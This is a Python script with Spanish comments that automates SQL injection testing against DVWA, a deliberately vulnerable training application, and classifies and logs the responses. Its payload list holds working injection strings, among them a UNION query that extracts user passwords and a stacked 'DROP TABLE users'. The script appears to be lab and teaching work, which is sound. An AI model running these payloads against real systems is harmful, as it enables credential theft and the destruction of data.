#!/usr/bin/env python3
"""
dvwa_sqli_scanner.py
----------------------
Herramienta de automatización para probar payloads de SQL Injection contra
DVWA (Damn Vulnerable Web Application) en los niveles Low y Medium.

Objetivo del proyecto:
    Este script no pretende sustituir herramientas profesionales como
    sqlmap, sino demostrar de forma didáctica y propia cómo se automatiza
    la detección de inyección SQL: iniciar sesión, enviar payloads,
    analizar la respuesta y registrar el resultado.

Flujo:
    1. Inicia sesión en DVWA con las credenciales proporcionadas.
    2. Para cada nivel de seguridad indicado (low, medium):
         a. Ajusta el nivel de seguridad de DVWA vía POST.
         b. Envía cada payload de la lista al formulario de SQL Injection.
         c. Analiza la respuesta HTML para detectar si la inyección tuvo
            éxito (heurística: aparición de múltiples usuarios o de un
            error SQL revelador).
    3. Genera un log en texto y un resumen en consola.

USO:
    python3 dvwa_sqli_scanner.py --url http://localhost --user admin --password password

IMPORTANTE — USO RESPONSABLE:
    Esta herramienta debe usarse ÚNICAMENTE contra una instancia de DVWA
    propia, desplegada localmente con fines educativos. No debe utilizarse
    contra sistemas de terceros sin autorización explícita.

Autor: Pablo
"""

from __future__ import annotations

import argparse
import logging
import re
import sys
import time
from dataclasses import dataclass
from pathlib import Path
from typing import List, Optional

import requests

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Payloads de prueba
# ---------------------------------------------------------------------------
# Cada payload incluye una breve descripción de la técnica que representa,
# para que el log generado sea autoexplicativo y útil para el informe.

@dataclass
class Payload:
    valor: str
    tecnica: str


PAYLOADS: List[Payload] = [
    Payload("1", "Valor de control (no es una inyección, sirve de referencia)"),
    Payload("1' OR '1'='1", "Tautología clásica con comillas simples"),
    Payload("1' OR '1'='1' -- ", "Tautología con comentario SQL para anular el resto de la query"),
    Payload("1 OR 1=1", "Tautología sin comillas (evade escapado básico de comillas)"),
    Payload("1' UNION SELECT user, password FROM users -- ", "Extracción de credenciales vía UNION"),
    Payload("1' AND '1'='2", "Condición falsa, sirve para confirmar inyección por diferencia de respuesta"),
    Payload("' OR ''='", "Variante de tautología sin valor numérico inicial"),
    Payload("1; DROP TABLE users", "Intento de inyección apilada (stacked query) — no se ejecuta en MySQL vía PHP por defecto, pero se prueba la respuesta"),
]


# ---------------------------------------------------------------------------
# Heurísticas de detección
# ---------------------------------------------------------------------------

def detectar_exito(html: str) -> tuple[str, str]:
    """
    Analiza la respuesta HTML de DVWA y clasifica el resultado del payload
    en tres categorías: EXITO, PARCIAL o BLOQUEADO.

    Returns:
        (exito, motivo): exito es True/False, motivo describe la señal usada.
        exito=True solo se da cuando hay evidencia de EXTRACCIÓN DE DATOS real
        (múltiples filas o un hash filtrado). Un simple error de sintaxis SQL
        NO cuenta como éxito de inyección: indica que el dato no se sanea
        antes de llegar a la consulta, pero por sí solo no demuestra que se
        haya alterado la lógica de la query ni extraído información. Eso se
        reporta aparte como hallazgo de "fuga de información" (ver PARCIAL).
    """
    # Señal 1 (ÉXITO): aparecen varios "First name" -> se filtraron múltiples filas.
    apariciones_nombre = len(re.findall(r"First name:", html))
    if apariciones_nombre > 1:
        return "EXITO", f"Se devolvieron {apariciones_nombre} resultados (esperado: 1)"

    # Señal 2 (ÉXITO): aparece un hash MD5 (32 hex) -> filtración de columna password.
    if re.search(r"\b[a-f0-9]{32}\b", html):
        return "EXITO", "Se detectó un posible hash MD5 en la respuesta (filtración de columna password)"

    # Señal 3 (PARCIAL): error de sintaxis SQL visible, pero sin extracción de datos.
    # Es un hallazgo real (fuga de información de error), pero NO equivale a
    # haber completado la inyección con éxito.
    if re.search(r"SQL syntax|mysqli?_|MariaDB", html, re.IGNORECASE):
        return "PARCIAL", "El servidor reveló un error de sintaxis SQL, pero sin evidencia de extracción de datos"

    return "BLOQUEADO", "Sin señales de inyección ni de fuga de información"


# ---------------------------------------------------------------------------
# Cliente DVWA
# ---------------------------------------------------------------------------

class DVWAClient:
    """Encapsula la sesión HTTP y las operaciones contra una instancia de DVWA."""

    def __init__(self, base_url: str, user: str, password: str) -> None:
        self.base_url = base_url.rstrip("/")
        self.user = user
        self.password = password
        self.session = requests.Session()

    def login(self) -> None:
        """Inicia sesión en DVWA, gestionando el token CSRF que exige el formulario."""
        logger.info("Iniciando sesión en %s como '%s'", self.base_url, self.user)

        login_page = self.session.get(f"{self.base_url}/login.php", timeout=10)
        token = self._extraer_csrf_token(login_page.text)

        respuesta = self.session.post(
            f"{self.base_url}/login.php",
            data={
                "username": self.user,
                "password": self.password,
                "Login": "Login",
                "user_token": token,
            },
            timeout=10,
        )

        # DVWA real: si el login falla, la página de respuesta vuelve a mostrar
        # el formulario de login con un mensaje de error ("Login failed").
        # Si tiene éxito, redirige a index.php (cambia la URL final).
        login_fallido = (
            "login.php" in respuesta.url and "Login failed" in respuesta.text
        )
        if login_fallido:
            raise RuntimeError(
                "No se pudo iniciar sesión. Verifica usuario/contraseña y que DVWA esté accesible."
            )
        logger.info("Sesión iniciada correctamente")

    def set_security_level(self, level: str) -> None:
        """Cambia el nivel de seguridad de DVWA (low, medium, high, impossible)."""
        logger.info("Ajustando nivel de seguridad a '%s'", level)

        pagina = self.session.get(f"{self.base_url}/security.php", timeout=10)
        token = self._extraer_csrf_token(pagina.text)

        self.session.post(
            f"{self.base_url}/security.php",
            data={"security": level, "seclev_submit": "Submit", "user_token": token},
            timeout=10,
        )

    def probar_sqli(self, payload: str, metodo: str = "GET") -> str:
        """
        Envía un payload al formulario de SQL Injection y devuelve el HTML
        de la respuesta para su posterior análisis.

        DVWA no es consistente entre niveles: en Low y High el formulario
        envía los datos por GET (se ve en la URL como ?id=...), pero en
        Medium el mismo formulario los envía por POST. Por eso este método
        acepta el verbo HTTP a usar.
        """
        if metodo == "POST":
            respuesta = self.session.post(
                f"{self.base_url}/vulnerabilities/sqli/",
                data={"id": payload, "Submit": "Submit"},
                timeout=10,
            )
        else:
            respuesta = self.session.get(
                f"{self.base_url}/vulnerabilities/sqli/",
                params={"id": payload, "Submit": "Submit"},
                timeout=10,
            )
        return respuesta.text

    @staticmethod
    def _extraer_csrf_token(html: str) -> Optional[str]:
        """DVWA incluye un campo oculto 'user_token' (CSRF) en sus formularios."""
        match = re.search(r"user_token['\"]\s+value=['\"]([a-f0-9]+)['\"]", html)
        return match.group(1) if match else ""


# ---------------------------------------------------------------------------
# Orquestación principal
# ---------------------------------------------------------------------------

def ejecutar_bateria(
    cliente: DVWAClient, niveles: List[str], payloads: List[Payload], log_path: Path
) -> None:
    """Ejecuta todos los payloads contra cada nivel indicado y escribe un log."""

    lineas_log: List[str] = []
    lineas_log.append("=" * 78)
    lineas_log.append("LOG DE PRUEBAS AUTOMATIZADAS — SQL INJECTION SOBRE DVWA")
    lineas_log.append(f"Fecha: {time.strftime('%d/%m/%Y %H:%M:%S')}")
    lineas_log.append("=" * 78)

    resumen_por_nivel: dict[str, dict[str, int]] = {}

    # DVWA envía el formulario de SQLi por GET en low/high, pero por POST en
    # medium (el campo es un <select> cuyo formulario usa method="POST").
    metodo_por_nivel = {"low": "GET", "medium": "POST", "high": "GET"}

    ETIQUETAS = {"EXITO": "VULNERABLE", "PARCIAL": "fuga parcial", "BLOQUEADO": "bloqueado"}

    for nivel in niveles:
        cliente.set_security_level(nivel)
        metodo = metodo_por_nivel.get(nivel, "GET")
        lineas_log.append(f"\n--- NIVEL: {nivel.upper()} (método HTTP: {metodo}) ---\n")
        conteo = {"EXITO": 0, "PARCIAL": 0, "BLOQUEADO": 0}

        for i, payload in enumerate(payloads, start=1):
            html = cliente.probar_sqli(payload.valor, metodo=metodo)
            categoria, motivo = detectar_exito(html)
            estado = ETIQUETAS[categoria]
            conteo[categoria] += 1

            linea = (
                f"[{i}/{len(payloads)}] {estado:<14} | payload: {payload.valor!r:<55} "
                f"| técnica: {payload.tecnica} | motivo: {motivo}"
            )
            lineas_log.append(linea)
            logger.info("  %s -> %s", payload.valor[:40], estado)

            time.sleep(0.3)  # pequeña pausa para no saturar el servidor local

        resumen_por_nivel[nivel] = conteo
        lineas_log.append(
            f"\nResumen {nivel.upper()}: {conteo['EXITO']}/{len(payloads)} con extracción de datos, "
            f"{conteo['PARCIAL']}/{len(payloads)} con fuga parcial (error SQL sin extracción), "
            f"{conteo['BLOQUEADO']}/{len(payloads)} bloqueados.\n"
        )

    lineas_log.append("=" * 78)
    lineas_log.append("RESUMEN GENERAL")
    for nivel, conteo in resumen_por_nivel.items():
        lineas_log.append(
            f"  {nivel.upper():<10}: {conteo['EXITO']} vulnerable(s) | "
            f"{conteo['PARCIAL']} fuga parcial | {conteo['BLOQUEADO']} bloqueado(s)"
        )
    lineas_log.append("=" * 78)

    log_path.parent.mkdir(parents=True, exist_ok=True)
    log_path.write_text("\n".join(lineas_log), encoding="utf-8")

    print("\n".join(lineas_log))
    logger.info("Log completo guardado en %s", log_path)


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Automatiza pruebas de SQL Injection contra DVWA (Low/Medium).",
    )
    parser.add_argument("--url", default="http://localhost", help="URL base de DVWA")
    parser.add_argument("--user", default="admin", help="Usuario de DVWA")
    parser.add_argument("--password", default="password", help="Contraseña de DVWA")
    parser.add_argument(
        "--levels",
        nargs="+",
        default=["low", "medium"],
        choices=["low", "medium", "high"],
        help="Niveles de seguridad a probar (por defecto: low medium)",
    )
    parser.add_argument(
        "--output",
        default="logs/sqli_scan_log.txt",
        help="Ruta del fichero de log de salida",
    )
    return parser.parse_args()


def main() -> int:
    args = parse_args()

    print(f"\n{'='*60}")
    print("  DVWA SQLi SCANNER — Auditoría automatizada")
    print(f"{'='*60}\n")

    cliente = DVWAClient(args.url, args.user, args.password)

    try:
        cliente.login()
    except RuntimeError as exc:
        logger.error(str(exc))
        return 1
    except requests.exceptions.ConnectionError:
        logger.error(
            "No se pudo conectar a %s. ¿Está DVWA corriendo en Docker?", args.url
        )
        return 1

    ejecutar_bateria(cliente, args.levels, PAYLOADS, Path(args.output))
    return 0


if __name__ == "__main__":
    sys.exit(main())
